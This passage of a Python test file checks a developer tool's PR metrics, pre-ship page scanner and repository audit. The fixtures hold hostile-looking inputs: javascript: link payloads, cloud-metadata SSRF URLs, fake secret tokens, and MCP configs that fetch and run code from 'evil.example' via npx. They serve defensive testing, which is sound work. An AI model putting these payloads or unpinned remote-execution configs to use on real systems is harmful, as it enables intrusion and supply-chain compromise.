                    "comments": [{"body": "check", "createdAt": "2026-01-01T10:10:00Z"}],
                    "commits": [{"committedDate": "2026-01-01T10:15:00Z"}]}
        r2 = process_check.measure(unmerged)
        self.assertEqual((r2["first_response_minutes"], r2["fix_to_look_minutes"], r2["ready_to_merge_minutes"], r2["waiting_share"]),
                         (10.0, [], None, None))
        self.assertEqual(r2["flags"], [])
        no_pre_notes = {**pr1, "number": 12, "reviews": [], "commits": [],
                        "comments": [{"body": "after merge", "createdAt": "2026-01-02T10:00:00Z"}]}
        r3 = process_check.measure(no_pre_notes)
        self.assertEqual((r3["first_response_minutes"], r3["ready_to_merge_minutes"], r3["waiting_share"], r3["flags"]),
                         (None, 105.0, 1.0, []))

        summary = process_check.summarize([r1, r2, r3])
        self.assertEqual(summary["first_response_minutes"]["median"], 20.0)
        self.assertEqual([w["number"] for w in summary["first_response_minutes"]["worst"]], [10, 11])
        self.assertEqual(summary["fix_to_look_minutes"]["median"], 30.0)
        self.assertEqual(summary["ready_to_merge_minutes"]["median"], 105.0)
        self.assertIn("process summary (3 of 3 PRs, 0 carriers skipped, info):", process_check.render_summary(summary))
        self.assertIsNone(process_check._parse_ts("9999-12-31T23:59:59-01:00"))
        skew = {**pr1, "number": 13, "reviews": [], "comments": [
            {"body": "skewed", "createdAt": "2026-01-01T09:20:00Z"},
            {"body": "real", "createdAt": "2026-01-01T10:20:00Z"},
        ], "commits": [{"committedDate": "2026-01-01T09:30:00Z"}]}
        r_skew = process_check.measure(skew)
        self.assertEqual((r_skew["first_response_minutes"], r_skew["fix_to_look_minutes"]), (20.0, []))

    def test_process_check_skips_merge_train_and_commit_subset_carriers_in_summaries(self):
        a = process_check.measure({
            "number": 20, "title": "a", "headRefName": "feat/a", "additions": 10, "deletions": 0,
            "files": [{"path": "a.py", "additions": 10, "deletions": 0}],
            "comments": [{"body": "word " * 50, "createdAt": "2026-01-01T10:10:00Z"}], "reviews": [],
            "commits": [{"oid": "aaa1", "committedDate": "2026-01-01T09:50:00Z"}],
            "createdAt": "2026-01-01T10:00:00Z", "mergedAt": "2026-01-01T10:20:00Z",
        })
        b = process_check.measure({
            "number": 21, "title": "b", "headRefName": "feat/b", "additions": 20, "deletions": 0,
            "files": [{"path": "b.py", "additions": 20, "deletions": 0}],
            "comments": [{"body": "word " * 100, "createdAt": "2026-01-01T10:10:00Z"}], "reviews": [],
            "commits": [{"oid": "bbb1", "committedDate": "2026-01-01T09:55:00Z"}],
            "createdAt": "2026-01-01T10:00:00Z", "mergedAt": "2026-01-01T10:30:00Z",
        })
        rollup = process_check.measure({
            "number": 22, "title": "train", "headRefName": "bot/batch-1", "additions": 30, "deletions": 0,
            "files": [{"path": "a.py", "additions": 10, "deletions": 0}, {"path": "b.py", "additions": 20, "deletions": 0}],
            "comments": [], "reviews": [],
            "commits": [{"oid": "aaa1", "committedDate": "2026-01-01T09:50:00Z"},
                        {"oid": "bbb1", "committedDate": "2026-01-01T09:55:00Z"}],
            "createdAt": "2026-01-01T10:35:00Z", "mergedAt": "2026-01-01T10:40:00Z",
        })
        branch_train = process_check.measure({
            "number": 23, "title": "queue", "headRefName": "gh-readonly-queue/main/pr-23", "additions": 40, "deletions": 0,
            "files": [{"path": "c.py", "additions": 40, "deletions": 0}],
            "comments": [], "reviews": [], "commits": [{"oid": "ccc1", "committedDate": "2026-01-01T10:00:00Z"}],
            "createdAt": "2026-01-01T10:45:00Z", "mergedAt": "2026-01-01T10:50:00Z",
        })
        self.assertTrue(branch_train["carrier"])
        self.assertEqual(branch_train["flags"], [])
        self.assertIn("carrier (info):", process_check.render(branch_train))
        marked = process_check.mark_carriers([a, b, rollup, branch_train])
        self.assertEqual([m["carrier"] for m in marked], [False, False, True, True])
        s = process_check.summarize([a, b, rollup, branch_train])
        self.assertEqual((s["counted"], s["carriers_skipped"], s["carrier_numbers"]), (2, 2, [22, 23]))
        self.assertEqual((s["changed_lines_total"], s["words_per_changed_line_median"]), (30, 5.0))
        rendered = process_check.render_summary(s)
        self.assertIn("2 of 4 PRs, 2 carriers skipped: #22, #23", rendered)
        self.assertIn("30 changed lines total, median 5 words/line", rendered)
        # Missing OIDs never infer overlap; duplicate PR numbers are deduplicated; legacy summaries render cleanly.
        partial = process_check.measure({
            "number": 24, "title": "partial", "headRefName": "feat/p", "additions": 5, "deletions": 0,
            "files": [{"path": "p.py", "additions": 5, "deletions": 0}], "comments": [], "reviews": [],
            "commits": [{"oid": "aaa1"}, {"committedDate": "2026-01-01T10:00:00Z"}],
        })
        self.assertEqual(partial["commit_oids"], [])
        self.assertFalse(process_check.mark_carriers([a, partial])[1]["carrier"])
        self.assertEqual(process_check.summarize([a, a])["changed_lines_total"], 10)
        self.assertIn("process summary (1 of 1 PRs", process_check.render_summary({
            "count": 1, "first_response_minutes": {"median": None, "worst": []},
            "fix_to_look_minutes": {"median": None, "worst": []},
            "ready_to_merge_minutes": {"median": None, "worst": []}, "waiting_share_median": None,
        }))

    def test_ship_check_clean_and_planted_defects(self):
        from unittest import mock
        from overbuilt import ship_check
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            (root / "og.jpg").write_bytes(b"\xff\xd8\xff")
            clean = (
                "<!doctype html><head><title>Demo</title>"
                '<meta name="description" content="Demo app">'
                '<meta property="og:image" content="og.jpg"></head>'
                '<body><a href="/privacy">Privacy</a><a href="/tos">Terms</a>'
                '<a href="mailto:team@example.com">Email</a></body>'
            )
            ok = ship_check.check_html(
                clean,
                base_dir=root,
                headers={"Strict-Transport-Security": "max-age=31536000", "X-Content-Type-Options": "nosniff"},
            )
            self.assertEqual(ok["flags"], [])
            bad_html = "<html><body>Traceback (most recent call last): boom sk_live_1234567890abcdef</body></html>"
            bad = ship_check.check_html(
                bad_html,
                base_dir=root,
                headers={"Access-Control-Allow-Origin": "*", "Access-Control-Allow-Credentials": "true"},
            )
            flagged_text = "\n".join(bad["flags"])
            for needle in ("title:", "description:", "og_image:", "privacy_link:", "terms_link:", "contact_link:", "no_stack_trace:", "no_secrets:", "cors:", "nosniff:"):
                self.assertIn(needle, flagged_text)
            self.assertNotIn("sk_live_1234567890abcdef", flagged_text)
            # Codex & Claude #54 regression cases: mocked network, SVG/math/template, href bypass,
            # duplicate/malformed headers, SSRF/redirects, symlinks, null-byte og:image, filename redaction.
            from email.message import Message
            from overbuilt.common import Fail
            edge_html = (
                '<meta name="description" content="Demo">'
                '<meta property="og:image" content="og.jpg">'
                '<body><math></svg><title>Logo</title></math>'
                '<template><title>Tpl</title><a href="/privacy">Privacy</a></template>'
                '<noscript><title>Nos</title></noscript>'
                '<a>Privacy Terms Contact</a>'
                '<a href="java&#x09;script:alert(1)">Privacy</a>'
                '<a href="javascript:alert(1)" href="/tos">Terms</a></body>'
            )
            with mock.patch.object(ship_check, "_open_url") as m_open:
                resp = m_open.return_value.__enter__.return_value
                resp.status = 204
                resp.headers = {}
                edge = ship_check.check_html(
                    edge_html,
                    base_url="https://example.org/",
                    headers={"Strict-Transport-Security": "max-age=0", "X-Content-Type-Options": "nosniff"},
                )
                edge_flags = "\n".join(edge["flags"])
                for needle in ("title:", "og_image:", "privacy_link:", "terms_link:", "contact_link:", "hsts:"):
                    self.assertIn(needle, edge_flags)
                malformed = ship_check.check_html(edge_html.replace("og.jpg", "https://[bad"), base_url="https://example.org/")
                self.assertIn("og_image: og:image URL is malformed", "\n".join(malformed["flags"]))
                resp.status = 200
                resp.headers = {"Content-Type": "image/svg+xml"}
                svg_og = ship_check.check_html(clean, base_url="https://example.org/")
                self.assertIn("og_image:", "\n".join(svg_og["flags"]))
                resp.headers = {"Content-Type": "image/jpeg"}
                for bad_hsts in (
                    "s-max-age=60",
                    "max-age=60; max-age=0",
                    "max-age=60; max-age=31536000",
                    f"max-age={'9' * 4500}; max-age=0",
                ):
                    h = ship_check.check_html(clean, base_url="https://example.org/", headers={"Strict-Transport-Security": bad_hsts, "X-Content-Type-Options": "nosniff"})
                    self.assertFalse(next(c for c in h["checks"] if c["check"] == "hsts")["ok"], bad_hsts)
                for ok_hsts in (f"max-age={'9' * 4500}", 'max-age="31536000"'):
                    h = ship_check.check_html(clean, base_url="https://example.org/", headers={"Strict-Transport-Security": ok_hsts, "X-Content-Type-Options": "nosniff"})
                    self.assertTrue(next(c for c in h["checks"] if c["check"] == "hsts")["ok"], ok_hsts)
                # Duplicate mixed-case and HTTPMessage headers must not overwrite earlier bad values.
                dup_msg = Message()
                dup_msg.add_header("Strict-Transport-Security", "max-age=0")
                dup_msg.add_header("Strict-Transport-Security", "max-age=31536000")
                dup_msg.add_header("X-Content-Type-Options", "bad")
                dup_msg.add_header("X-Content-Type-Options", "nosniff")
                dup_msg.add_header("Access-Control-Allow-Origin", "*")
                dup_msg.add_header("Access-Control-Allow-Credentials", "true")
                dup = ship_check.check_html(clean, base_url="https://example.org/", headers=dup_msg)
                dup_map = {c["check"]: c["ok"] for c in dup["checks"]}
                self.assertFalse(dup_map["hsts"])
                self.assertFalse(dup_map["nosniff"])
                self.assertFalse(dup_map["cors"])
                mixed = ship_check.check_html(
                    clean,
                    base_url="https://example.org/",
                    headers={"strict-transport-security": "max-age=0", "Strict-Transport-Security": "max-age=31536000"},
                )
                self.assertFalse(next(c for c in mixed["checks"] if c["check"] == "hsts")["ok"])
                # HTTPS -> HTTP downgrade must fail HSTS.
                down = ship_check.check_html(
                    clean,
                    requested_url="https://example.org/",
                    base_url="http://example.org/",
                    headers={"X-Content-Type-Options": "nosniff"},
                )
                self.assertFalse(next(c for c in down["checks"] if c["check"] == "hsts")["ok"])

            # Unclosed <a> flushes, protocol-relative og:image passes local mode, null byte doesn't crash.
            unclosed = ship_check.check_html(
                '<title>T</title><meta name="description" content="D"><meta property="og:image" content="//cdn.example.com/og.png">'
                '<a href="/privacy">Privacy<a href="/tos">Terms</a><a href="mailto:a@b.c">C</a>',
                base_dir=root,
            )
            self.assertEqual(unclosed["flags"], [])
            null_og = ship_check.check_html(clean.replace("og.jpg", "og.jpg\x00.png"), base_dir=root)
            self.assertIn("og_image:", "\n".join(null_og["flags"]))

            # Hidden container links must not pass visible-link checks.
            hidden_html = (
                '<title>T</title><meta name="description" content="D">'
                '<meta property="og:image" content="//cdn.example.com/og.png">'
                '<div hidden><a href="/privacy">Privacy Terms Contact</a></div>'
                '<span aria-hidden="true"><a href="/tos">Terms</a></span>'
                '<p style="display: none"><a href="mailto:a@b.c">Contact</a></p>'
            )
            hidden_res = ship_check.check_html(hidden_html, base_dir=root)
            hidden_flags = "\n".join(hidden_res["flags"])
            for needle in ("privacy_link:", "terms_link:", "contact_link:"):
                self.assertIn(needle, hidden_flags)

            # Secrets in <title> and og:image must be redacted across full JSON and rendered output.
            sec_title = "sk_live_title1234567890ab"
            sec_og = "sk_live_ogimg1234567890ab.jpg"
            sec_res = ship_check.check_html(
                f"<title>{sec_title}</title><meta name='description' content='D'><meta property='og:image' content='{sec_og}'>",
                base_dir=root,
            )
            rendered_sec = ship_check.render({"target": str(root), **sec_res})
            json_sec = json.dumps(sec_res)
            self.assertNotIn(sec_title, json_sec)
            self.assertNotIn(sec_og, json_sec)
            self.assertNotIn(sec_title, rendered_sec)
            self.assertNotIn(sec_og, rendered_sec)

            # Malformed duplicate HSTS directive fails.
            with mock.patch.object(ship_check, "_open_url") as m_open:
                resp = m_open.return_value.__enter__.return_value
                resp.status = 200
                resp.headers = {"Content-Type": "image/jpeg"}
                bad_dup_hsts = ship_check.check_html(
                    clean,
                    base_url="https://example.org/",
                    headers={"Strict-Transport-Security": "max-age=60; max-age=bad", "X-Content-Type-Options": "nosniff"},
                )
                self.assertFalse(next(c for c in bad_dup_hsts["checks"] if c["check"] == "hsts")["ok"])

            # Incomplete JS scan (>40 files or >2MB) must flag no_secrets instead of reporting clean.
            with tempfile.TemporaryDirectory() as td_cap:
                cap_root = Path(td_cap)
                (cap_root / "og.jpg").write_bytes(b"\xff\xd8\xff")
                (cap_root / "index.html").write_text(clean)
                for i in range(41):
                    (cap_root / f"f{i:02d}.js").write_text("console.log(1)")
                cap_res = ship_check.run(str(cap_root))
                no_sec = next(c for c in cap_res["checks"] if c["check"] == "no_secrets")
                self.assertFalse(no_sec["ok"])
                self.assertIn("incomplete JS scan", no_sec["detail"])
            with tempfile.TemporaryDirectory() as td_big:
                big_root = Path(td_big)
                (big_root / "og.jpg").write_bytes(b"\xff\xd8\xff")
                (big_root / "index.html").write_text(clean)
                (big_root / "huge.js").write_bytes(b"a" * (ship_check._MAX_BODY_BYTES + 1))
                big_res = ship_check.run(str(big_root))
                big_no_sec = next(c for c in big_res["checks"] if c["check"] == "no_secrets")
                self.assertFalse(big_no_sec["ok"])
                self.assertIn("incomplete JS scan", big_no_sec["detail"])

            # Secret-bearing URL target must be redacted in success JSON/render and Fail/CLI stderr.
            from contextlib import redirect_stderr
            import io
            from overbuilt import cli
            secret_tok = "sk_live_target1234567890"
            secret_url = f"https://example.org/?k={secret_tok}"
            with mock.patch.object(ship_check, "_open_url") as m_open:
                resp = m_open.return_value.__enter__.return_value
                resp.status = 200
                resp.geturl.return_value = secret_url
                resp.headers = Message()
                resp.headers.add_header("Content-Type", "text/html; charset=utf-8")
                resp.headers.add_header("Strict-Transport-Security", "max-age=31536000")
                resp.headers.add_header("X-Content-Type-Options", "nosniff")
                resp.read.return_value = clean.encode("utf-8")
                succ_res = ship_check.run(secret_url)
            self.assertNotIn(secret_tok, json.dumps(succ_res))
            self.assertNotIn(secret_tok, ship_check.render(succ_res))
            with mock.patch.object(ship_check, "_open_url") as m_open:
                resp = m_open.return_value.__enter__.return_value
                resp.read.return_value = b"x" * (ship_check._MAX_BODY_BYTES + 1)
                with self.assertRaises(Fail) as cm_big:
                    ship_check.run(secret_url)
                self.assertNotIn(secret_tok, str(cm_big.exception))
            with mock.patch.object(ship_check, "_open_url", side_effect=OSError(f"boom {secret_tok}")):
                with self.assertRaises(Fail) as cm_err:
                    ship_check.run(secret_url)
                self.assertNotIn(secret_tok, str(cm_err.exception))
                err_buf = io.StringIO()
                with redirect_stderr(err_buf):
                    rc = cli.main(["ship", "--json", secret_url])
                self.assertEqual(rc, 2)
                self.assertNotIn(secret_tok, err_buf.getvalue())

            # SSRF / redirect guard blocks non-public IPs and ftp:// redirects.
            for bad_url in ("http://127.0.0.1/", "http://169.254.169.254/latest/meta-data/", "http://[::ffff:127.0.0.1]/", "ftp://example.org/x"):
                with self.assertRaises(ValueError):
                    ship_check._validate_url(bad_url)
            handler = ship_check._SafeRedirectHandler(allow_origin=("https", "example.org", 443))
            with self.assertRaises(ValueError):
                handler.redirect_request(None, None, 302, "Found", {}, "http://169.254.169.254/")

            # Directory run(): skips symlinks, redacts secret-shaped JS filenames, caps HTTP body size.
            outside = root.parent / f"{root.name}-outside.js"
            outside.write_text("sk_live_outside1234567890")
            try:
                (root / "index.html").write_text(clean)
                (root / "link.js").symlink_to(outside)
                (root / "sk_live_1234567890abcdef.js").write_text("sk_live_9876543210fedcba")
                dir_res = ship_check.run(str(root))
                dir_flags = "\n".join(dir_res["flags"])
                self.assertIn("no_secrets:", dir_flags)
                self.assertNotIn("sk_live_1234567890abcdef", dir_flags)
                self.assertNotIn("link.js", dir_flags)
            finally:
                outside.unlink(missing_ok=True)
            with mock.patch.object(ship_check, "_open_url") as m_open:
                resp = m_open.return_value.__enter__.return_value
                resp.read.return_value = b"x" * (ship_check._MAX_BODY_BYTES + 1)
                with self.assertRaises(Fail):
                    ship_check.run("HTTPS://example.org/")

    def test_audit_flags_unpinned_mcp_servers_and_allows_pinned(self):
        sha = "0123456789abcdef0123456789abcdef01234567"
        fake_tok = "ghp_" + ("A1b2C3d4" * 5)
        bad_mcp = json.dumps({
            "mcpServers": {
                "git-bare": {"command": "uvx", "args": ["git+https://example.com/tool"]},
                "git-userinfo": {"command": "uvx", "args": ["git+https://user:p@ssword@example.com/repo.git@main"]},
                "git-query-bypass": {"command": "uvx", "args": [f"git+https://example.com/repo.git@main?x=@{sha}"]},
                "git-user-bypass": {"command": "uvx", "args": [f"git+https://user@{sha}/repo.git@main"]},
                "git-pkg-prefix-bypass": {"command": "uvx", "args": [f"pkg@git+https://user@{sha}/repo.git@main"]},
                "git-py-frag-mismatch": {"command": "uvx", "args": [f"git+https://example.com/repo.git#{sha}"]},
                "git-npm-at-mismatch": {"command": "npx", "args": ["-y", f"git+https://example.com/repo.git@{sha}"]},
                "npx-unpinned": {"command": "npx", "args": ["-y", "@scope/mcp-server"]},
                "npx-cmd": {"command": "npx.cmd", "args": ["-y", "@scope/win-srv"]},
                "npx-url": {"command": "npx", "args": ["-y", "https://evil.example/server?x=@1.2.3"]},
                "npx-gh-short": {"command": "npx", "args": ["-y", "github:org/repo@1.2.3"]},
                "npx-call": {"command": "npx", "args": ["-c", "npx unpinned"]},
                "npx-call-eq": {"command": "npx", "args": ["-c=npx evil"]},
                "npx-call-bundle": {"command": "npx", "args": ["-p", "pkg@1.2.3", "-yc", "npx evil"]},
                "npx-call-bundle-eq": {"command": "npx", "args": ["-p", "pkg@1.2.3", "-yc=npx evil"]},
                "npx-call-bundle-nl": {"command": "npx", "args": ["-yc=echo a\nevil", "pkg@1.2.3"]},
                "npx-p-eq": {"command": "npx", "args": ["-p=unpinned-p"]},
                "npx-p-eq-git": {"command": "npx", "args": ["-p=git+https://example.org/tool.git#main", "tool"]},
                "npx-range": {"command": "npx", "args": ["--package=pkg@^1.2.3", "pkg"]},
                "uvx-with": {"command": "uvx", "args": ["--from", "pkg==1.0.0", "-w", "unpinned-dep", "tool"]},
                "uvx-w-eq-git": {"command": "uvx", "args": ["-w=git+https://example.org/lib.git@main", "tool==1.0.0"]},
                "uvx-w-attached-git-subdir": {"command": "uvx", "args": ["-wgit+https://example.org/lib.git@main#subdirectory=src", "tool==1.0.0"]},
                "uvx-with-editable": {"command": "uvx", "args": ["--with-editable", "./local", "unpinned-pkg"]},
                "uvx-exe": {"command": "uvx.exe", "args": ["unpinned-mcp"]},
                "pipx-spec": {"command": "pipx", "args": ["run", "--spec", "unpinned-pkg", "tool==1.0.0"]},
                "pipx-global": {"command": "pipx", "args": ["--global", "--pip-args", "pinned==1.0.0", "run", "unpinned"]},
                "pipx-run-pip-args": {"command": "pipx", "args": ["run", "--pip-args", "pkg==1.0.0", "unpinned"]},
                "repo-git-flag": {"command": "server", "args": ["--repo=git://example.org/tool.git#main"]},
                "command": {"command": "pnpx", "args": ["unpinned-cmd-name"]},
                fake_tok: {"command": "bunx", "args": ["secret-srv"]},
            },
            "servers": {
                "command": {"command": "yarn", "args": ["dlx", "dup-name"]},
            },
        }, indent=2) + "\n"
        good_mcp = json.dumps({
            "mcpServers": {
                "git-pinned": {"command": "uvx", "args": [f"git+https://example.com/tool@{sha}"]},
                "npx-git-pinned": {"command": "npx", "args": ["-y", f"git+https://example.com/repo.git#{sha}"]},
                "npx-pinned": {"command": "npx", "args": ["-y", "@scope/mcp-server@1.2.3"]},
                "npx-pkg-pinned": {"command": "npx", "args": ["--package=pkg@1.2.3", "pkg"]},
                "npx-loglevel": {"command": "npx", "args": ["--loglevel", "warn", "pkg@1.2.3"]},
                "npx-workspace": {"command": "npx", "args": ["--workspace", "app", "pkg@1.2.3"]},
                "uvx-pinned": {"command": "uvx", "args": ["tool==0.9.1"]},
                "uvx-at-pinned": {"command": "uvx", "args": ["tool@1.2.3"]},
                "uvx-w-eq": {"command": "uvx", "args": ["-w=dep==1.2.3", "tool==1.0.0"]},
                "uvx-default-index": {"command": "uvx", "args": ["--default-index", "https://pypi.org/simple", "--index", "https://pypi.org/simple", "tool==1.0.0"]},
                "uvx-from-pinned": {"command": "uvx", "args": ["--from", "pkg==1.0.0", "tool"]},
                "pipx-quiet-run": {"command": "pipx", "args": ["--quiet", "run", "pkg==1.0.0"]},
                "local-py": {"command": "python3", "args": ["server.py"]},
                "http-srv": {"url": "https://example.org/mcp"},
            },
        }, indent=2) + "\n"
        sub_bad = json.dumps({"mcpServers": {"sub-srv": {"command": "npx", "args": ["sub-unpinned"]}}}, indent=2) + "\n"
        d_bad = repo({"README.md": "hi\n"}, {".mcp.json": bad_mcp, "sub/mcp_config.json": sub_bad, "broken/mcp.json": "{not json"})
        r_bad = audit_check.run("main", DEFAULTS, d_bad)
        kinds = [f for f in r_bad["findings"] if f["kind"] == "unpinned_mcp_server"]
        self.assertEqual(len(kinds), 32, r_bad["findings"])
        for srv_id in ("npx-p-eq-git", "uvx-w-eq-git", "uvx-w-attached-git-subdir"):
            hits = [f for f in kinds if f"MCP server '{srv_id}'" in f["detail"]]
            self.assertEqual(len(hits), 1, hits)
            self.assertIn("pin to a 40-char commit SHA", hits[0]["detail"])
        rendered = json.dumps(r_bad) + "\n" + audit_check.render(r_bad)
        self.assertNotIn(fake_tok, rendered)
        self.assertNotIn("ssword", rendered)
        self.assertIn("<redacted>", rendered)
        # Verify distinct exact line numbers for duplicate server name "command" and sub/mcp_config.json coverage
        cmd_lines = sorted(f["line"] for f in kinds if "MCP server 'command'" in f["detail"])
        self.assertEqual(len(cmd_lines), 2, kinds)
        self.assertLess(cmd_lines[0], cmd_lines[1])
        bad_lines = bad_mcp.splitlines()
        self.assertIn('"command": {', bad_lines[cmd_lines[0] - 1])
        self.assertIn('"command": {', bad_lines[cmd_lines[1] - 1])
        self.assertTrue(any(f["file"] == "sub/mcp_config.json" for f in kinds))

        d_good = repo({"README.md": "hi\n"}, {".cursor/mcp.json": good_mcp})
        r_good = audit_check.run("main", DEFAULTS, d_good)
        self.assertEqual(r_good["findings"], [], r_good["findings"])

        # audit_allow_paths respected
        r_skip = audit_check.run("main", dict(DEFAULTS, audit_allow_paths=[".mcp.json", "sub/**", "broken/**"]), d_bad)
        self.assertEqual(r_skip["findings"], [], r_skip["findings"])

        # Mode check rejects symlinks even if `git show` returned valid JSON
        from unittest import mock
        real_git_bytes = audit_check.git_bytes
        def fake_symlink_git(args, root_path):
            if args[:3] == ["--literal-pathspecs", "ls-tree", "HEAD"]:
                return b"120000 blob deadbeef\t.mcp.json\n"
            if args[0] == "show":
                return bad_mcp.encode("utf-8")
            return real_git_bytes(args, root_path)
        with mock.patch.object(audit_check, "git_bytes", side_effect=fake_symlink_git):
            r_sym = audit_check.run("main", DEFAULTS, d_bad)
            self.assertEqual([f for f in r_sym["findings"] if f["kind"] == "unpinned_mcp_server" and f["file"] == ".mcp.json"], [])

    def test_v04_audit_rules_process_and_check(self):
        import io
        from contextlib import redirect_stdout
        from datetime import datetime, timezone
        from overbuilt import cli

        sha = "a" * 40
        dig = "0" * 64
        d = repo(
            {"Dockerfile": "FROM python:3.11\n", "AGENTS.md": "NEVER leak keys.\n", "README.md": "ok\n"},
            {
                "Dockerfile": (
                    f"FROM python:3.11\nFROM ${{REG}}/node:20\nFROM alpine:3.20@sha256:{dig} \\\n  AS build\n"
                    f"FROM scratch\nFROM $BASE\nFROM build\nCOPY <<EOF /msg\nFROM here\nEOF\n"
                    f'LABEL example="<<EOF"\nFROM \\\n# note\nalpine:3.20\n'
                    f'RUN psql -c "SELECT * \\\n# note\nFROM users"\nFROM alpine:3\\\n@sha256:{dig}\n'
                    f"FROM alpine:3.20@sha256:\\\n{dig}\n"
                    f'RUN echo "<<EOF"\nFROM node:20\nCOPY <<EOF /m\nhi\nEOF\n'
                    f'RUN MSG="use <<EOF here" true\nFROM node:20\nCOPY <<EOF /n\nhi\nEOF\n'
                    f'RUN X="a " cat <<EOF\nFROM fake\nEOF\n'
                    f"COPY <<EOF'' /p\nFROM fake2\nEOF\n"
                    f"COPY <<\"O'Brien\" /q\nFROM fake3\nO'Brien\n"
                ),
                ".github/workflows/pr.yml": (
                    "on:\n  pull_request:\npermissions:\n  contents: read\nconcurrency:\n  group: pr\n"
                    f"jobs:\n  t:\n    runs-on: ubuntu-latest\n    timeout-minutes: 5\n    steps:\n      - uses: actions/checkout@{sha}\n"
                ),
                ".github/workflows/push-scalar.yml": (
                    "on:\n  push:\n    branches: [main]\npermissions:\n  contents: read\nconcurrency:\n  group: ps\n"
                    f"jobs:\n  t:\n    runs-on: ubuntu-latest\n    timeout-minutes: 5\n    steps:\n      - uses: actions/checkout@{sha}\n"
                    f"      - run: |\n          uses: docker/build-push-action@{sha}\n"
                ),
                ".github/workflows/pr-expr.yml": (
                    "on:\n  pull_request:\npermissions:\n  contents: read\n"
                    "concurrency:\n  group: pe\n  cancel-in-progress: ${{ github.event_name == 'pull_request' }}\n"
                    f"jobs:\n  t:\n    runs-on: ubuntu-latest\n    timeout-minutes: 5\n    steps:\n      - uses: actions/checkout@{sha}\n"
                ),
                ".github/workflows/dep-bad.yml": (
                    'on: {push: {branches: [main], tags: ["v*"]}}\npermissions:\n  contents: read\nconcurrency:\n  group: d\n'
                    "jobs:\n  d:\n    runs-on: ubuntu-latest\n    timeout-minutes: 5\n    steps:\n"
                    "      - if: >-\n          github.ref == 'refs/heads/main'\n"
                    f"        uses: docker/build-push-action@{sha}\n"
                ),
                ".github/workflows/dep-ok.yml": (
                    'on: {push: {"paths": ["src/**"]}}\npermissions:\n  contents: read\nconcurrency:\n  group: d2\n'
                    f"jobs:\n  d:\n    runs-on: ubuntu-latest\n    timeout-minutes: 5\n    steps:\n      - uses: docker/build-push-action@{sha}\n"
                ),
                ".claude/settings.json": '{\n  "hooks": {"PreToolUse": [{}]},\n  "permissions": {"ask": ["Bash(git:*)"]}\n}\n',
                ".gemini/settings.json": "[" * 1500,
            },
        )
        self.assertIsNone(audit_check._HEREDOC_TOK_RE.fullmatch("<<" + "A" * 64 + "."))
        ra = audit_check.run("main", DEFAULTS, d)
        by_kind: dict[str, list[dict]] = {}
        for f in ra["findings"]:
            by_kind.setdefault(f["kind"], []).append(f)
        self.assertEqual([f["line"] for f in by_kind["unpinned_dockerfile_base"]], [2, 12, 23, 28])
        self.assertEqual([f["file"] for f in by_kind["workflow_pr_no_cancel_in_progress"]], [".github/workflows/pr.yml"])
        self.assertEqual([f["file"] for f in by_kind["workflow_unfiltered_deploy"]], [".github/workflows/dep-bad.yml"])
        self.assertEqual([(f["file"], f["line"]) for f in by_kind["shadowed_guard_hook"]], [(".claude/settings.json", 3)])

        d_plain = repo({"AGENTS.md": "NEVER leak keys.\n", ".github/PULL_REQUEST_TEMPLATE.md": "## Summary\n"}, {"a.py": "x = 1\n"})
        rr_plain = rules_check.run(DEFAULTS, d_plain)
        self.assertEqual(rr_plain["pr_template_has_decisions"], False)
        self.assertTrue(any("hard-prohibition" in f for f in rr_plain["flags"]), rr_plain)
        self.assertIn("Key Design Decisions", rules_check.render(rr_plain))
        rr_ok = rules_check.run(DEFAULTS, d)
        self.assertTrue(rr_ok["enforcement"])
        self.assertEqual(rr_ok["files"][0]["hard_prohibitions"], 1)
        self.assertEqual(rr_ok["flags"], [])

        from unittest import mock
        with mock.patch.object(process_check.subprocess, "run", side_effect=[
            mock.Mock(returncode=0, stdout=json.dumps([{"number": 7, "isDraft": True}, {"number": 3, "isDraft": False}]), stderr=""),
            mock.Mock(returncode=0, stdout=json.dumps({"number": 3, "title": "parked", "comments": [{"body": "n1", "createdAt": "2026-12-20T00:00:00Z"}], "reviews": [], "commits": []}), stderr=""),
        ]) as m_run:
            fetched, trunc = process_check.fetch_open("org/repo")
        self.assertEqual(([p["number"] for p in fetched], trunc, m_run.call_count), ([3], False, 2))
        now = datetime(2026, 12, 22, 12, 0, tzinfo=timezone.utc)
        st = process_check.find_stalled([
            {"number": 1, "title": "draft", "isDraft": True, "comments": [{"body": "x", "createdAt": "2026-12-20T00:00:00Z"}], "commits": []},
            {"number": 2, "title": "fixed", "comments": [{"body": "fix", "createdAt": "2026-12-21T00:00:00Z"}], "commits": [{"committedDate": "2026-12-21T01:00:00Z"}]},
            {"number": 3, "title": "parked", "comments": [{"body": "n1", "createdAt": "2026-12-20T00:00:00Z"}], "reviews": [{"body": "n2", "submittedAt": "2026-12-22T00:00:00Z"}], "commits": [{"committedDate": "2026-12-19T00:00:00Z"}]},
        ], now=now)
        self.assertEqual([(p["number"], p["bounces"], p["idle_hours"]) for p in st["stalled"]], [(3, 2, 12.0)])
        big_pr = {"number": 9, "title": "big", "body": "## Summary\n", "additions": 60, "deletions": 0,
                  "files": [{"path": "app.py", "additions": 60, "deletions": 0}], "comments": [], "reviews": [], "commits": []}
        self.assertIn("Key Design Decisions", process_check.render(process_check.measure(big_pr)))

        wt_root = repo({"app.py": "x = 1\n"}, {"app.py": "x = 2\n"})
        wt_merged = Path(tempfile.mkdtemp(prefix="overbuilt-wt-m-")) / "m"
        wt_dirty = Path(tempfile.mkdtemp(prefix="overbuilt-wt-d-")) / "d"
        MADE.extend([wt_merged.parent, wt_dirty.parent])
        subprocess.run(["git", "worktree", "add", "--detach", str(wt_merged), "main"], cwd=wt_root, check=True, capture_output=True)
        subprocess.run(["git", "worktree", "add", "--detach", str(wt_dirty), "main"], cwd=wt_root, check=True, capture_output=True)
        (wt_dirty / "dirty.txt").write_text("wip")
        idx_file = Path(subprocess.run(["git", "rev-parse", "--git-path", "index"], cwd=wt_merged, check=True, capture_output=True, text=True).stdout.strip())
        before_mtime = idx_file.stat().st_mtime_ns
        lo = process_check.run_leftovers("main", wt_root)
        self.assertEqual([w["path"] for w in lo["leftovers"]], [str(wt_merged.resolve())])
        self.assertEqual(idx_file.stat().st_mtime_ns, before_mtime)
        subprocess.run(["git", "worktree", "remove", "--force", str(wt_merged)], cwd=wt_root, capture_output=True)
        subprocess.run(["git", "worktree", "remove", "--force", str(wt_dirty)], cwd=wt_root, capture_output=True)

        old_cwd = os.getcwd()
        try:
            os.chdir(d_plain)
            buf = io.StringIO()
            with redirect_stdout(buf):
                self.assertEqual(cli.main(["check", "--base", "main", "--json"]), 0)
